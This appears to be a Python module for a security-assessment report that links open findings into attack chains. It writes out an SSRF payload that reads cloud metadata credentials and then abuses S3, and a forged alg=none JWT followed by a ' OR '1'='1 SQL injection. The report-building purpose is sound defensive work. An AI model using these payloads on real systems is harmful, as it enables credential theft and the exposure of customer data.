from __future__ import annotations

CHAINS = [
    {"id": "C1", "title": "Partner webhook to cloud credentials to customer statements",
     "needs": ["ssrf", "imds-v2", "iam-wildcard"], "cut": "imds-v2", "impact": "critical",
     "business": "An unauthenticated caller reads every customer's statement objects from S3.",
     "steps": [
         ("POST /webhooks/partner", '{"callback":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}',
          "200: body echoes the role name ledger-irsa-role", "ssrf reaches the metadata service"),
         ("POST /webhooks/partner", '{"callback":".../security-credentials/ledger-irsa-role"}',
          "200: AccessKeyId ASIA...SAMPLE, Token ...", "imds-v2 not required and hop limit 2 let the pod read it"),
         ("aws s3 ls s3://*  (stolen role, simulated)", "ListBuckets, GetObject statements/2026-11.csv",
          "200: 14 buckets listed, object read", "iam-wildcard grants s3:* on *"),
     ]},
    {"id": "C2", "title": "Forged token to injected report query",
     "needs": ["jwt-alg", "sqli"], "cut": "jwt-alg", "impact": "high",
     "business": "A caller with no account forges a token, then reads other accounts' rows through the report filter.",
     "steps": [
         ("GET /reports", 'Authorization: Bearer <alg=none, sub=admin>', "200: accepted as admin", "jwt-alg: header alg is trusted"),
         ("GET /reports?account=1' OR '1'='1", "(forged token)", "200: 8,214 rows across accounts", "sqli: filter interpolated into text()"),
     ]},
]


def build(findings: list[dict]) -> list[dict]:
    open_cats = {f["category"]: f["id"] for f in findings if f["status"] == "open"}
    out = []
    for c in CHAINS:
        if all(n in open_cats for n in c["needs"]):
            out.append({**c, "links": {n: open_cats[n] for n in c["needs"]},
                        "steps": [dict(zip(("request", "payload", "response", "because"), s, strict=True)) for s in c["steps"]]})
    return out
